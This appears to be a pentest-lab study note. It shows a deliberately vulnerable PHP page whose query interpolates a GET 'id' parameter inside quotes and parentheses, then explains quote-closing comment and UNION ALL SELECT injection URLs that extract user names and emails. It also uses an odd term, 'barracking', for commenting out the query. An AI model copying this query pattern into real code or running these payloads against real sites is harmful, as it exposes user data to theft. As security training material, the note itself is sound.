# error-based-string3.php

```bash
vim error-based-string3.php
```

```php
<?php

// Include the database connection settings
include("connection.php");

?>

<!DOCTYPE html>
<html>
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Error Based String - Without quote</title>
</head>
<body>

<div style="margin-top:70px; color:#FFF; font-size:23px; text-align:center;">
  <h1><span class="style4">Error based string</span></h1>
  <font size="3" color="#666666">
    <?php
    // Check if 'id' parameter is provided in the URL
    if (isset($_GET['id'])) {
        // Get the 'id' value from GET request
        $id = $_GET['id'];

        // Construct SQL query placing the id inside single quotes
        $query = "SELECT * FROM users WHERE id=('$id') LIMIT 0,1";

        // Display the query for debugging / error-based SQL injection
        // echo $query . "<br>";

        // Execute the query on the database connection
        $result = mysqli_query($connection, $query);

        // If query fails, print database error and abort script
        if (!$result) {
            die("Database Query Failed: " . print_r(mysqli_error($connection), true));
        }

        // Fetch and display user data if available
        while ($row = mysqli_fetch_assoc($result)) {
            echo '<font color="#0000ff">';
            echo 'Your ID: - ' . $row['id'] . "<br>";
            echo 'Your User Name: - ' . $row['name'];
            echo '</font>';
        }
    }
    ?>
  </font>
</div>

</body>
</html>
```

The term "Barrack the query" here refers to commenting out the rest of the SQL query after injecting payloads, effectively terminating it. In the context of the given vulnerable URL and the use of `id=2')` as the injection point followed by comment symbols, here's an explanation:

## Commenting (Barracking) the Query with `')`

- The input: `2') -- ` closes the opening single quote in the original query and uses `--` (double hyphen) followed by space to comment out the rest of the SQL statement.
- This converts the query from:

```sql
SELECT * FROM users WHERE id=('2') LIMIT 0,1
```

to:

```sql
SELECT * FROM users WHERE id=('2') -- <rest is commented out>
```

- This terminates the WHERE clause early, potentially altering logic or avoiding syntax errors for injected payloads.


## Example URLs Based on Your Input

1. **Commenting out the rest:**
```text
http://192.0.2.31/web-pentest/error-based-string3.php?id=2') --%20
```

- Injected string closes the original quote and comments out the rest, useful to stop query parsing beyond this point.

2. **Union-based data extraction:**
```text
http://192.0.2.31/web-pentest/error-based-string3.php?id=2') union all select group_concat(name),group_concat(email),3,4,5 from users --%20
```

- Closes the quote, then performs a UNION ALL selecting concatenated names and emails from the users table, leveraging columns count (5) matching original query.

- The trailing `--%20` comments out any trailing unwanted SQL to prevent syntax errors.

## Summary

- The payload `') -- ` is classic for terminating a quoted string and commenting out the rest of the original query.
- `%20` is URL encoding for a space, required after `--` to make the comment effective in SQL.
- Using `union all select ...` after closing the string allows combining attacker-controlled data extraction with the original query result.

This technique is typical for SQL injection on queries where the parameter is enclosed in quotes. It helps to end the original query and inject controlled subqueries or commands safely.

## Related
- [[Error-based-Basic-Injection]] — concept behind this PoC
- [[Payloads-for-error-based-SQL-injection-to-extract-information]] — payloads for this PoC
- [[Different-forms-of-building-SQL-queries]] — vulnerable query patterns
- [[Database-Enumeration]] — enumerate extracted data
- [[Sqlmap]] — automate exploitation
